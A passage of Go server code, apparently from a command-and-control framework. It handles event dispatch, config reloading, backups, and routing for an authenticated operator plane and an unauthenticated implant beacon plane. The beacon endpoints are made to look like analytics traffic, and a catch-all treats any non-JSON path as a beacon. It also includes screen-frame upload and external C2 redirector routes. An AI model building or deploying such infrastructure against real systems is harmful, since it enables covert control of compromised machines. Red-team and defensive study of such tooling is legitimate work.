		s.dispatchEvent(evt, true)
	})
	s.migrateAutomationRules()
	s.registerBuiltinAutomations()

	s.monitorCollector = NewMonitorCollector(s)
	s.monitorCollector.Start()

	return s
}

// dispatchEvent dispatches webhooks, notifications, alerts, and automation rules for an event.
func (s *Server) dispatchEvent(evt Event, includeAlert bool) {
	if evt.AgentID != "" {
		tid, ok := s.agentTenantOf(evt.AgentID)
		if !ok {
			slog.Warn("Event dropped: tenant attribution failed", "agent_id", evt.AgentID, "type", evt.Type)
			return
		}
		evt.TenantID = tid
	}
	s.triggerWebhooks(evt)
	s.triggerEmailNotifications(evt)
	if includeAlert {
		s.TriggerAlertForEvent(evt)
	}
	rules := s.loadAutomationRules()
	for _, rule := range rules {
		if rule.Enabled && rule.EventType == string(evt.Type) && rule.TenantID == evt.TenantID {
			s.evaluateRule(evt, rule)
		}
	}
}

func (s *Server) InitOptimizations(configPath string) {
	s.configPath = configPath
	s.configReloader = NewConfigReloader(s.cfg, configPath, func(cfg *config.Config, changed []string) {
		slog.Info("Config reloaded, applying runtime changes", "changed", changed)

		s.configMu.Lock()
		s.cfg.CopyFrom(cfg)
		s.configMu.Unlock()
		// Malleable/profile settings are part of the delivered network config;
		// refresh every agent on its next beacon rather than waiting for the
		// periodic window.
		s.markNetworkConfigChanged()

		// Table-driven sync: every hot token either runs its Apply hook or
		// is documented live-read (Apply == nil). Static tokens are rejected
		// upstream in reload(); seeing one here is a programming error.
		byToken := make(map[string]reloadGroup, len(reloadGroups()))
		for _, g := range reloadGroups() {
			byToken[g.Token] = g
		}
		outcome := &reloadOutcome{At: time.Now(), Failed: map[string]string{}}
		for _, field := range changed {
			g, ok := byToken[field]
			if !ok {
				outcome.Failed[field] = "unknown token (diffConfig/table drift)"
				continue
			}
			if g.Mode != reloadHot {
				outcome.Failed[field] = "static field requires restart"
				continue
			}
			outcome.Changed = append(outcome.Changed, field)
			if g.Apply == nil {
				outcome.Applied = append(outcome.Applied, field)
				continue
			}
			if err := g.Apply(s); err != nil {
				slog.Error("Config reload hook failed, previous value kept where possible", "field", field, "err", err)
				outcome.Failed[field] = err.Error()
				continue
			}
			outcome.Applied = append(outcome.Applied, field)
			slog.Info("Config reload hook applied", "field", field)
		}
		if len(outcome.Failed) == 0 {
			outcome.Failed = nil
		}
		recordReloadOutcome(outcome)
		s.LogAuditRecord(nil, "config_reload", "settings", "", "fields: "+strings.Join(outcome.Applied, ","), len(outcome.Failed) == 0, nil)

		// Invalidate automation rule cache so next request fetches fresh rules
		s.automationRulesMu.Lock()
		s.automationRulesAt = time.Time{}
		s.automationRulesMu.Unlock()

		// Invalidate nav stats cache
		s.navStatsCacheMu.Lock()
		s.navStatsCache = nil
		s.navStatsCacheMu.Unlock()

		slog.Info("Config reload applied successfully")
	})
	// r.cfg aliases s.cfg until the first reload re-points it, so diffConfig
	// must read it under the same lock the settings saves now write under.
	s.configReloader.TrackLiveConfig(&s.configMu)
	if err := s.configReloader.Start(); err != nil {
		slog.Warn("Failed to start config reloader", "error", err)
	}

	backupDir := filepath.Join(s.cfg.Server.DataDir, "backups")

	var err error
	s.backupManager, err = NewBackupManager(s.db, s.cfg.Database.Path, backupDir, s.backupKeyHex())
	if err != nil {
		slog.Warn("Failed to initialize backup manager", "error", err)
		s.noteBackupManagerFailure()
		return
	}

	if s.metrics != nil {
		s.backupManager.setResultObserver(s.observeBackupResult)
	}
	s.backupManager.Sidecar = func() backupSidecar {
		keyID := s.backupKeyID()
		s.configMu.RLock()
		defer s.configMu.RUnlock()
		return backupSidecar{
			Version:       "fbk1",
			CreatedAt:     time.Now().UTC().Format(time.RFC3339),
			KeyID:         keyID,
			ServerVersion: ServerVersion,
			Host:          s.cfg.Server.Host,
			Port:          s.cfg.Server.Port,
			TLSEnabled:    s.cfg.Server.TLSEnabled,
			DBDriver:      s.cfg.Database.Driver,
		}
	}
	if retain := s.cfg.Backup.Retain; retain > 0 {
		s.backupManager.SetRetention(retain)
	}

	schedule := s.cfg.Backup.Schedule
	if schedule == "" {
		schedule = "daily"
	}
	if err := s.backupManager.Start(schedule); err != nil {
		slog.Warn("Failed to start backup manager", "error", err)
		s.noteBackupManagerFailure()
	}
	s.updateBackupMetrics(time.Now())
}

func (s *Server) SetupRoutes() { // config-lock: boot, before the listener serves
	// CORS middleware — applies to all routes
	s.router.Use(middleware.CORSWithOrigins(func() []string {
		s.configMu.RLock()
		defer s.configMu.RUnlock()
		return append([]string(nil), s.cfg.Server.AllowedOrigins...)
	}))

	// Two planes, one process. By default they share this engine. With
	// server.console_listen the operator plane gets its own engine AND its own
	// listener, so the port a redirector points at has no login route in its handler
	// table at all (server.console_enabled is the single-port form of the same idea).
	if s.consoleEnabled() && s.consoleListenAddr() != "" {
		s.consoleRouter = s.newPlaneEngine()
		s.registerOperatorPublicRoutes(s.consoleRouter)
		s.registerOperatorPlane(s.consoleRouter)
		s.registerBeaconPublicRoutes(s.router)
		s.registerBeaconPlane(s.router)
		return
	}

	if s.consoleEnabled() {
		s.registerOperatorPublicRoutes(s.router)
		s.registerOperatorPlane(s.router)
	} else {
		slog.Warn("Operator plane disabled (server.console_enabled: false): serving the beacon plane only — no operator API or login endpoint")
	}
	s.registerBeaconPublicRoutes(s.router)
	s.registerBeaconPlane(s.router)
}

// registerOperatorPlane registers the authenticated operator surface on one engine.
//
// The order inside the group matters only for readability: gin matches on the path,
// and every handler here sits behind the same middleware chain (plane guard, auth,
// CSRF, body limit, per-user rate limit, audit, activity).
func (s *Server) registerOperatorPlane(engine *gin.Engine) {
	auth := engine.Group("/")
	auth.Use(s.operatorPlaneGuard())
	auth.Use(s.operatorAuth())
	if !s.noAccountAuth {
		auth.Use(s.operatorCSRF())
	}
	// JSON routes share a small default. Multipart uploads and the raw bundle
	// verifier enforce their own larger limits inside the handler.
	auth.Use(func(c *gin.Context) {
		if limit := authBodyLimit(c.Request.Method, c.Request.URL.Path, c.ContentType()); limit > 0 && c.Request.Body != nil {
			c.Request.Body = http.MaxBytesReader(c.Writer, c.Request.Body, limit)
		}
		c.Next()
	})
	auth.Use(s.apiRateLimiter.LimitByUser())
	auth.Use(s.AuditMiddleware())
	auth.Use(s.ActivityMiddleware())
	{
		s.registerAgentRoutes(auth)
		s.registerAgentCommandRoutes(auth)
		s.registerAutomationRoutes(auth)
		s.registerTaskRoutes(auth)
		s.registerCredentialRoutes(auth)
		s.registerGenerateRoutes(auth)
		s.registerListenerRoutes(auth)
		s.registerReconRoutes(auth)
		s.registerSettingsRoutes(auth)
		s.registerDebugRoutes(auth)
		s.registerUserRoutes(auth)
		s.registerCampaignRoutes(auth)
		s.registerIntegrationRoutes(auth)
		s.registerDNSRoutes(auth)
		s.registerExtendedRoutes(auth)
		s.registerAPIKeyRoutes(auth)
	}
	// Registered after the groups above, but part of the same operator plane.
	s.registerMonitorRoutes(auth)
	s.registerDashboardCharts(auth)
	s.registerBOFRoutes(auth)
	s.registerMiscRoutes(auth)

	// Protected REST API (authentication required). The operator-plane guard
	// (operator_allowed_cidrs + operator mTLS) applies here too: these routes
	// are the scripting/automation surface, so leaving them outside the guard
	// let any authenticated caller bypass the operator network policy.
	// /api/v1/health stays exempt so container/orchestrator probes keep working.
	restAPI := engine.Group("/api/v1")
	restAPI.Use(s.operatorPlaneGuardExcept("/api/v1/health"))
	restAPI.Use(s.operatorAuth())
	restAPI.Use(s.operatorCSRF())
	restAPI.Use(middleware.RequestBodyLimit(MaxJSONBodySize))
	restAPI.Use(s.apiRateLimiter.LimitByUser())
	{
		s.registerAPIRoutes(restAPI)
	}
}

// registerBeaconPlane registers the unauthenticated implant surface on one engine:
// the beacon endpoints, the root-level beacon URIs, the catch-all that turns unknown
// non-JSON paths into beacon decodes, and external C2. None of it requires a session, and none of it changes when
// the operator plane moves to its own port.
func (s *Server) registerBeaconPlane(engine *gin.Engine) {
	// Agent Beacon API (no auth — agents check in unauthenticated)
	beaconAPI := engine.Group("/api/v1")
	beaconAPI.Use(s.rateLimiter.Limit())
	// Bounds work in progress, not just arrivals: the rate limiter above lets a burst
	// through within its window, and this keeps that burst from occupying the pool.
	beaconAPI.Use(s.beaconAdmission())
	beaconAPI.Use(s.trafficMiddleware())
	beaconAPI.Use(middleware.RequestBodyLimit(BeaconMaxBodySize))
	{
		beaconAPI.POST("/beacon", s.handleBeacon)
		beaconAPI.POST("/screen_frame", s.handleScreenFrame)

		// Legacy beacon aliases kept for already-deployed implants.
		beaconAPI.POST("/generate_204", s.handleBeacon)
		beaconAPI.POST("/th", s.handleBeacon)
		beaconAPI.GET("/generate_204", s.handleBeacon)
		beaconAPI.GET("/th", s.handleBeacon)
		// Default analytics-mimic endpoint (canonical default beacon_uri).
		beaconAPI.POST("/collect", s.handleBeacon)
		beaconAPI.GET("/collect", s.handleBeacon)
	}

	// Root-level beacon routes (the default beacon_uri does not include the /api/v1/ prefix).
	// These sit outside the beaconAPI group, so apply the same rate limit and
	// traffic capture explicitly. Without the limiter, these endpoints were an
	// unbounded path into the decrypt hot path.
	engine.POST("/generate_204", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)
	// GET carries the limit too: handleBeacon does c.GetRawData() which
	// buffers the whole body BEFORE decodeBeaconEnvelope's length check can
	// fire — an unauthenticated chunked body was a memory-amplification vector.
	engine.GET("/generate_204", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)
	engine.POST("/collect", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)
	engine.GET("/collect", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)

	// Catch-all for beacon URIs that predate the default /collect endpoint.
	engine.GET("/th", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)
	engine.POST("/th", middleware.RequestBodyLimit(BeaconMaxBodySize), s.rateLimiter.Limit(), s.beaconAdmission(), s.trafficMiddleware(), s.handleBeacon)
	// Gate on the Accept header so JSON operator requests on
	// unmatched paths still answer 404 while any non-JSON client falls through
	// to beacon decoding, which rejects non-beacon bodies with 400. Rate limit + body limit apply
	// before the decrypt hot path in all cases.
	engine.NoRoute(func(c *gin.Context) {
		if c.GetHeader("Accept") != "application/json" {
			trafficStart := time.Now()
			defer s.recordTrafficRequest(c, trafficStart)
			middleware.RequestBodyLimit(BeaconMaxBodySize)(c)
			if c.IsAborted() {
				return
			}
			s.rateLimiter.Limit()(c)
			if c.IsAborted() {
				return
			}
			// Same admission bound as the named beacon routes: the catch-all is where a
			// profile-baked URI lands, so it must not be the unbounded way in.
			s.beaconAdmission()(c)
			if c.IsAborted() {
				return
			}
			s.handleBeacon(c)
			return
		}
		respondError(c, http.StatusNotFound, "not found")
	})

	// External C2 (redirector-facing, no auth, rate-limited)
	extc2 := engine.Group("/extc2/v1")
	extc2.Use(s.rateLimiter.Limit())
	{
		extc2.POST("/receive", s.handleExtC2Receive)
		extc2.POST("/send", s.handleExtC2Send)
	}
}
